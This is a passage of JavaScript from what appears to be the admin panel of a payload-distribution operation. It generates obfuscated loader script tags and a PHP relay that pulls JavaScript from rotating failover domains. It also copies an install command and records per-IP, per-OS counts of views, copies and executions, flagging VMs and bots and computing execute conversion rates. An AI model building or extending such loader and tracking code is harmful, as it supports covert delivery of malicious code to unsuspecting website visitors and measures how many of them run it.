    + '<button class="bridge-ip-del" onclick="deleteBridgeIp(\'' + escAttr(ip) + '\')" title="' + escAttr(t('delete')) + '">✕</button>'
    + '</div>'
  ).join('');
  ips.forEach(ip => checkBridgeHealth(ip));
}

async function checkBridgeHealth(ip) {
  const dot = document.querySelector('[data-dot="' + CSS.escape(ip) + '"]');
  const meta = document.querySelector('[data-meta="' + CSS.escape(ip) + '"]');
  if (!dot) return;
  try {
    const fd = new FormData();
    fd.append('action', 'user_bridge_health');
    fd.append('ip', ip);
    const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
    const data = await res.json();
    dot.classList.remove('is-checking');
    if (data.online) {
      dot.classList.add('is-online');
      if (meta) meta.textContent = data.ms + 'ms';
    } else {
      dot.classList.add('is-offline');
      if (meta) meta.textContent = 'offline';
    }
  } catch (e) {
    dot.classList.remove('is-checking');
    dot.classList.add('is-offline');
    if (meta) meta.textContent = 'error';
  }
}

async function deleteBridgeIp(ip) {
  const fd = new FormData();
  fd.append('action', 'user_bridge_delete_ip');
  fd.append('ip', ip);
  await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
  await loadUserDomains();
}

async function copyUserDomainInstall(btn) {
  const cmd = _userDomainInstall || document.getElementById('udomainInstallCmd')?.textContent || '';
  if (!cmd || cmd === '—') {
    const msg = document.getElementById('udomainBridgeMsg');
    if (msg) { msg.textContent = t('user_bridge_need_domain'); msg.style.color = '#e07070'; }
    return;
  }
  try {
    await navigator.clipboard.writeText(cmd);
    if (btn) {
      const prev = btn.textContent;
      btn.textContent = t('copied') || 'OK';
      setTimeout(() => { btn.textContent = prev; }, 1200);
    }
  } catch (e) {}
}

let _streamSelectedDomains = [];

function renderStreamDomainPicker(selectedDomains) {
  const allow = new Set(embedPanelDomains().map(d => d.domain));
  _streamSelectedDomains = [...(selectedDomains || [])].filter(d => allow.has(d)).slice(0, 2);
  _renderDomainPickerInto('streamDomainPicker', _streamSelectedDomains, toggleStreamDomain);
  updateFailoverEmbed();
}

let _newStreamSelectedDomains = [];

function renderNewStreamDomainPicker() {
  const allow = new Set(embedPanelDomains().map(d => d.domain));
  _newStreamSelectedDomains = _newStreamSelectedDomains.filter(d => allow.has(d)).slice(0, 2);
  _renderDomainPickerInto('newStreamDomainPicker', _newStreamSelectedDomains, toggleNewStreamDomain);
}

function toggleNewStreamDomain(domain) {
  const idx = _newStreamSelectedDomains.indexOf(domain);
  if (idx !== -1) _newStreamSelectedDomains.splice(idx, 1);
  else if (_newStreamSelectedDomains.length < 2) _newStreamSelectedDomains.push(domain);
  renderNewStreamDomainPicker();
  updateStreamPreview();
}

function _renderDomainPickerInto(containerId, selected, toggleFn) {
  const el = document.getElementById(containerId);
  if (!el) return;
  const list = embedPanelDomains();
  if (!list.length) {
    el.innerHTML = '<span class="sdomain-no-domains">' + escHtml(t('no_domains')) + '</span>';
    return;
  }
  const roles = [t('domain_role_script'), t('domain_role_backup')];
  el.innerHTML = list.map(d => {
    const idx = selected.indexOf(d.domain);
    const sel = idx !== -1;
    const disabled = !sel && selected.length >= 2;
    return `<div class="sdomain-item${sel ? ' selected' : ''}${disabled ? ' disabled' : ''}"
      data-domain="${escAttr(d.domain)}">
      ${sel ? `<span class="sdomain-order">${idx + 1}</span>` : ''}
      <span class="sdomain-label">${escHtml(d.domain)}</span>
      ${sel ? `<span class="sdomain-role">${escHtml(roles[idx] || '')}</span>` : '<span class="sdomain-pick">+</span>'}
    </div>`;
  }).join('');
  el.querySelectorAll('.sdomain-item').forEach(item => {
    item.addEventListener('click', () => {
      if (item.classList.contains('disabled')) return;
      toggleFn(item.dataset.domain);
    });
  });
}

function toggleStreamDomain(domain) {
  const idx = _streamSelectedDomains.indexOf(domain);
  if (idx !== -1) {
    _streamSelectedDomains.splice(idx, 1);
  } else {
    if (_streamSelectedDomains.length >= 2) return;
    _streamSelectedDomains.push(domain);
  }
  renderStreamDomainPicker(_streamSelectedDomains);
}

async function saveStreamDomains() {
  const ctx = _streamSettingsCtx;
  if (!ctx) return;
  const fd = new FormData();
  fd.append('action', 'stream_set_domains');
  fd.append('token', ctx.token);
  _streamSelectedDomains.forEach(d => fd.append('domain_ids[]', d));
  if (!_streamSelectedDomains.length) fd.append('domain_ids', '[]');
  const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
  const data = await res.json();
  if (data.ok) {
    const btn = document.getElementById('streamSettingsSaveDomains');
    if (btn) { const orig = btn.textContent; btn.textContent = t('saved'); setTimeout(() => btn.textContent = orig, 1800); }
    const s = getStreamByToken(ctx.token);
    if (s) {
      s.domain_ids = data.domain_ids || [..._streamSelectedDomains];
      if (data.payload_host) _payloadHost = data.payload_host;
      if (data.embed_host) _embedHost = data.embed_host;
      const hosts = streamHosts(s.domain_ids, s.payload_host, s.embed_host || data.embed_host);
      s.embed_host = hosts.embed;
      s.payload_host = hosts.payload;
      s.api_url = apiUrl(s.token, s.stream_path, hosts.embed);
      s.embed_src = embedScriptSrc(s.token, s.stream_path, s.pastebin_loader_raw || '', hosts.embed);
      applyStreamLinkCards(s);
    }
    ensureStreamStaticPs(true).catch(() => {});
    updateFailoverEmbed();
  }
}

let _failoverTab = 'script';

function switchFailoverTab(btn, tab) {
  _failoverTab = tab;
  document.querySelectorAll('.failover-tab-btn').forEach(b => b.classList.remove('active'));
  btn.classList.add('active');
  const scriptWrap = document.getElementById('failoverEmbedScript');
  const phpWrap = document.getElementById('failoverEmbedPhp');
  if (scriptWrap) scriptWrap.style.display = tab === 'script' ? '' : 'none';
  if (phpWrap) phpWrap.style.display = tab === 'php' ? '' : 'none';
}

function buildFailoverScriptTag(domains, streamPath, token) {
  if (!domains || !domains.length) return '';
  const urls = domains.map(d => {
    const path = streamPath ? `${d}/${streamPath}/api` : `${d}/api.php?t=${encodeURIComponent(token)}`;
    return 'https://' + path;
  });
  return '<scr' + 'ipt>\n' + obfuscateJsLoader(urls) + '\n<' + '/script>';
}

function buildFailoverPhpPlugin(domains, streamPath, token) {
  if (!domains || !domains.length) return '';
  const urlsPhp = domains.map(d => {
    const path = streamPath ? `${d}/${streamPath}/api` : `${d}/api.php?t=${token}`;
    return `'https://${path}'`;
  }).join(', ');
  const open = '<' + '?php';
  const close = '?' + '>';
  return open + `
$urls=[${urlsPhp}];
foreach($urls as $u){
  $js=@file_get_contents($u,false,stream_context_create(['http'=>['timeout'=>4]]));
  if($js){header('Content-Type:application/javascript');echo $js;exit;}
}
` + close;
}

function updateFailoverEmbed() {
  const ctx = _streamSettingsCtx;
  const scriptEl = document.getElementById('failoverEmbedScript');
  const phpEl = document.getElementById('failoverEmbedPhpCode');
  if (!ctx || !_streamSelectedDomains.length) {
    if (scriptEl) scriptEl.innerHTML = '<span class="failover-no-domains">' + escHtml(t('no_domains')) + '</span>';
    if (phpEl) phpEl.innerHTML = '<span class="failover-no-domains">' + escHtml(t('no_domains')) + '</span>';
    return;
  }
  const tag = buildFailoverScriptTag(_streamSelectedDomains, ctx.sp, ctx.token);
  const php = buildFailoverPhpPlugin(_streamSelectedDomains, ctx.sp, ctx.token);
  if (scriptEl) scriptEl.textContent = tag;
  if (phpEl) phpEl.textContent = php;
}

document.addEventListener('DOMContentLoaded', () => {
  const saveDomainsBtn = document.getElementById('streamSettingsSaveDomains');
  if (saveDomainsBtn) saveDomainsBtn.addEventListener('click', saveStreamDomains);
  const copyFailoverBtn = document.getElementById('streamSettingsCopyFailover');
  if (copyFailoverBtn) copyFailoverBtn.addEventListener('click', () => {
    const active = _failoverTab === 'php'
      ? document.getElementById('failoverEmbedPhpCode')?.textContent
      : document.getElementById('failoverEmbedScript')?.textContent;
    if (active) copyText(active);
  });
  document.getElementById('setNotifyTest')?.addEventListener('click', testNotify);
  document.getElementById('setNotifyFetch')?.addEventListener('click', fetchNotifyChat);
  document.getElementById('setNotifyClear')?.addEventListener('click', clearNotifyBot);
  document.getElementById('setAuditChatTest')?.addEventListener('click', testAuditChat);
  loadUserDomains().catch(() => {});
});

async function testAuditChat() {
  const hint = document.getElementById('setAuditChatHint');
  const chat = document.getElementById('setAuditChat')?.value?.trim() || '';
  const fd = new FormData();
  fd.append('action', 'admin_audit_chat_test');
  fd.append('chat_id', chat);
  try {
    const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
    const data = await res.json();
    if (hint) {
      hint.textContent = data.ok ? t('notify_audit_saved') : t('notify_audit_fail');
      hint.style.color = data.ok ? '#6dbf7e' : '#e07070';
    }
  } catch (e) {
    if (hint) {
      hint.textContent = t('error');
      hint.style.color = '#e07070';
    }
  }
}

function osLabel(code) {
  const map = {
    windows: 'Windows',
    macos: 'macOS',
    linux: 'Linux',
    mobile: 'Mobile',
    unknown: t('os_unknown') || 'Unknown',
  };
  return map[String(code || '').toLowerCase()] || (code || 'Unknown');
}

function osIconSvg(code) {
  const c = String(code || '').toLowerCase();
  if (c === 'windows') {
    return '<svg viewBox="0 0 24 24"><path d="M3 5.5 10.5 4.4v6.7H3V5.5zm0 13 7.5 1.1v-6.8H3v5.7zM11.5 4.2 21 3v8.1h-9.5V4.2zm0 16.6L21 22v-8.2h-9.5v6.9z" fill="currentColor" stroke="none"/></svg>';
  }
  if (c === 'macos') {
    return '<svg viewBox="0 0 24 24"><path d="M16.7 12.4c0-2.1 1.7-3.1 1.8-3.2-1-1.4-2.5-1.6-3-1.7-1.3-.1-2.5.8-3.1.8-.7 0-1.7-.7-2.8-.7-1.4 0-2.8.9-3.5 2.2-1.5 2.6-.4 6.5 1.1 8.6.7 1 1.6 2.2 2.7 2.1 1.1-.1 1.5-.7 2.8-.7s1.7.7 2.8.7c1.2 0 1.9-1 2.6-2 .8-1.2 1.1-2.3 1.1-2.4-.1 0-2.2-.8-2.2-3.4zM14.6 5.6c.6-.7 1-1.7.9-2.6-.9 0-1.9.6-2.5 1.3-.6.6-1 1.6-.9 2.5 1 .1 1.9-.5 2.5-1.2z" fill="currentColor" stroke="none"/></svg>';
  }
  if (c === 'linux') {
    return '<svg viewBox="0 0 24 24"><circle cx="12" cy="8" r="3.2"/><path d="M8.2 11.5c.8 3.2 1.4 5.8 1.1 8.2.9.4 1.8.7 2.7.7s1.8-.3 2.7-.7c-.3-2.4.3-5 1.1-8.2"/><path d="M9.2 20.2c-1.6.6-3 .4-3.6-.6-.7-1.2.1-2.6 1.5-3.4"/><path d="M14.8 20.2c1.6.6 3 .4 3.6-.6.7-1.2-.1-2.6-1.5-3.4"/></svg>';
  }
  if (c === 'mobile') {
    return '<svg viewBox="0 0 24 24"><rect x="7" y="2.5" width="10" height="19" rx="2"/><line x1="11" y1="18" x2="13" y2="18"/></svg>';
  }
  return '<svg viewBox="0 0 24 24"><circle cx="12" cy="12" r="9"/><path d="M12 8v4"/><circle cx="12" cy="16" r=".8" fill="currentColor" stroke="none"/></svg>';
}

function renderOs(list) {
  const cnt = document.getElementById('cntOs');
  const track = document.getElementById('osShareTrack');
  const legend = document.getElementById('osLegend');
  const el = document.getElementById('osList');
  if (!el) return;

  const rows = (list || []).map(d => ({
    os: String(d.os || 'unknown').toLowerCase() || 'unknown',
    views: +d.views || 0,
    copies: +d.copies || 0,
    executes: +d.executes || 0,
  })).sort((a, b) => b.views - a.views);

  const totalViews = rows.reduce((s, x) => s + x.views, 0) || 1;
  const max = Math.max(...rows.map(x => x.views), 1);
  if (cnt) cnt.textContent = t('os_n', { n: rows.length });
  pulsePanel(el.closest('.card'));

  if (!rows.length) {
    if (track) track.innerHTML = '';
    if (legend) legend.innerHTML = '';
    el.innerHTML = '<span class="dash-muted">' + escHtml(t('no_data')) + '</span>';
    return;
  }

  if (track) {
    track.innerHTML = rows.map(r => {
      const share = Math.max(r.views / totalViews * 100, r.views ? 2 : 0);
      return `<div class="os-share-seg is-${escAttr(r.os)}" style="flex:${share}" title="${escAttr(osLabel(r.os))}: ${Math.round(r.views / totalViews * 1000) / 10}%"></div>`;
    }).join('');
  }

  if (legend) {
    legend.innerHTML = rows.map(r => {
      const pct = Math.round(r.views / totalViews * 1000) / 10;
      return `<span class="os-legend-item is-${escAttr(r.os)}"><span class="os-legend-dot"></span>${escHtml(osLabel(r.os))} <span class="os-legend-pct">${pct}%</span></span>`;
    }).join('');
  }

  el.innerHTML = rows.map((r, i) => {
    const pct = Math.round(r.views / totalViews * 1000) / 10;
    const bar = Math.round(r.views / max * 100);
    return `
      <div class="os-tile is-${escAttr(r.os)} live-in" style="--i:${i};animation-delay:${Math.min(i * 0.07, 0.45)}s">
        <div class="os-tile-top">
          <div class="os-tile-name">
            <span class="os-tile-ico">${osIconSvg(r.os)}</span>
            ${escHtml(osLabel(r.os))}
          </div>
          <div class="os-tile-share">${pct}%</div>
        </div>
        <div class="os-tile-stats">
          <span><b>${r.views}</b> ${escHtml(t('stat_views'))}</span>
          <span><b>${r.copies}</b> ${escHtml(t('stat_copies'))}</span>
          <span><b>${r.executes}</b> ${escHtml(t('stat_exec'))}</span>
        </div>
        <div class="os-tile-bar"><i style="--w:${bar}%"></i></div>
      </div>`;
  }).join('');
}

function syncStatsResetTokenBtn() {
  const btn = document.getElementById('statsResetTokenBtn');
  if (!btn) return;
  const tok = document.getElementById('tokenFilter')?.value || 'all';
  btn.style.display = (!tok || tok === 'all') ? 'none' : '';
}

function resetStatsScope(scope, domain) {
  const tok = document.getElementById('tokenFilter')?.value || 'all';
  let title = t('stats_reset_title');
  let text = '';
  if (scope === 'token') {
    if (!tok || tok === 'all') {
      alert(t('stats_reset_pick_token'));
      return;
    }
    text = t('stats_reset_token_confirm', { token: tok });
  } else if (scope === 'mine') {
    text = t('stats_reset_mine_confirm');
  } else if (scope === 'global') {
    text = t('stats_reset_global_confirm');
  } else if (scope === 'domain') {
    if (!domain) return;
    text = t('stats_reset_domain_confirm', { domain });
  } else {
    return;
  }
  openConfirmModal(title, text, async () => {
    const fd = new FormData();
    fd.append('action', 'stats_reset');
    fd.append('scope', scope);
    if (scope === 'token') fd.append('token', tok);
    if (scope === 'domain') {
      fd.append('domain', domain);
      if (tok && tok !== 'all') fd.append('token', tok);
    }
    try {
      const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
      const data = await res.json();
      if (!data.ok) {
        alert(t('error') + ': ' + (data.error || 'unknown'));
        return;
      }
      await loadData();
    } catch (e) {
      alert(t('error') + ': ' + (e.message || 'network'));
    }
  }, t('stats_reset_confirm_btn'));
}

function renderIPs(list) {
  document.getElementById('cntIPs').textContent = t('ips_n', { n: list.length });
  pulsePanel(document.getElementById('ipsBody')?.closest('.card'));
  document.getElementById('ipsBody').innerHTML = list.length
    ? list.map((ip, i) => `
        <tr class="live-in" style="--i:${i}">
          <td class="td-ip"><span class="ip-link" onclick="showIpHistory('${ip.ip.replace(/'/g,"\\'")}')">${ip.ip}</span>${(+ip.is_vm===1)?' <span class="tag tag-vm">VM</span>':''}${(+ip.is_bot===1)?' <span class="tag tag-bot">bot</span>':''}</td>
          <td>
            <div style="display:flex;align-items:center;gap:6px">
              ${flagImg(ip.country_code)}
              <span class="td-dim">${ip.country||'—'}</span>
              ${ip.city ? `<span class="dash-muted">${ip.city}</span>` : ''}
            </div>
          </td>
          <td class="td-num ev-view">${ip.views||0}</td>
          <td class="td-num ev-copy">${ip.copies||0}</td>
          <td class="td-num ev-execute">${ip.executes||0}</td>
          <td class="td-dim" style="font-size:11px">${timeAgo(ip.last_seen)}</td>
        </tr>`).join('')
    : '<tr><td colspan="6" class="dash-empty">' + escHtml(t('no_data')) + '</td></tr>';
}

function renderFeed(list) {
  const cnt = document.getElementById('cntFeed');
  if (cnt) cnt.textContent = list.length;
  const el = document.getElementById('feedList');
  if (!el) return;
  el.innerHTML = list.length
    ? list.slice(0,40).map((e, i) => `
        <div class="feed-row" style="--i:${i}">
          <span class="feed-time">${timeAgo(e.created_at)}</span>
          ${flagImg(e.country_code)}
          <span class="feed-ip ip-link" onclick="showIpHistory('${e.ip.replace(/'/g,"\\'")}')">${e.ip}</span>
          <span class="feed-loc">${e.city||e.country||''}</span>
          ${evTag(e.event, e.is_vm, e.is_bot, e.launch_reason)}
        </div>`).join('')
    : '<span class="dash-muted">' + escHtml(t('no_data')) + '</span>';
}

function renderTokens(list) {
  document.getElementById('tokensBody').innerHTML = list.length
    ? list.map(row => {
        const views = +row.views||0, exec = +row.executes||0;
        const conv = views > 0 ? Math.round(exec/views*100) : 0;
        const cls  = conv >= 20 ? 'conv-hi' : conv >= 5 ? 'conv-mid' : 'conv-lo';
        const name = escHtml(row.label || row.stream_path || String(row.token || '').slice(0, 12) || t('file'));
        const rawName = row.label || row.stream_path || String(row.token || '');
        return `<tr>
          <td class="td-file" title="${escAttr(rawName)}">${name}</td>
          <td class="td-num ev-view">${views}</td>
          <td class="td-num ev-copy">${+row.copies||0}</td>
          <td class="td-num ev-execute">${exec}</td>
          <td class="${cls} td-num">${conv}%</td>
        </tr>`;
      }).join('')
    : '<tr><td colspan="5" class="dash-empty">' + escHtml(t('no_data')) + '</td></tr>';
}

function fillTokenFilter(list) {
  const sel = document.getElementById('tokenFilter');
  if (!sel) return;
  const prev = sel.value || 'all';
  const allLabel = sel.querySelector('option[value="all"]')?.textContent || t('all_tokens') || 'All files';
  sel.innerHTML = '';
  const all = document.createElement('option');
  all.value = 'all';
  all.textContent = allLabel;
  sel.appendChild(all);
  const rows = [...(list || [])].sort((a, b) => {
    const an = String(a.label || a.stream_path || a.token || '').toLowerCase();
    const bn = String(b.label || b.stream_path || b.token || '').toLowerCase();
    return an.localeCompare(bn, undefined, { numeric: true, sensitivity: 'base' });
  });
  rows.forEach(row => {
    const tok = String(row.token || '');
    if (!tok) return;
    const o = document.createElement('option');
    o.value = tok;
    o.textContent = row.label || row.stream_path || tok.slice(0, 12);
    sel.appendChild(o);
  });
  if ([...sel.options].some(o => o.value === prev)) sel.value = prev;
  else sel.value = 'all';
}
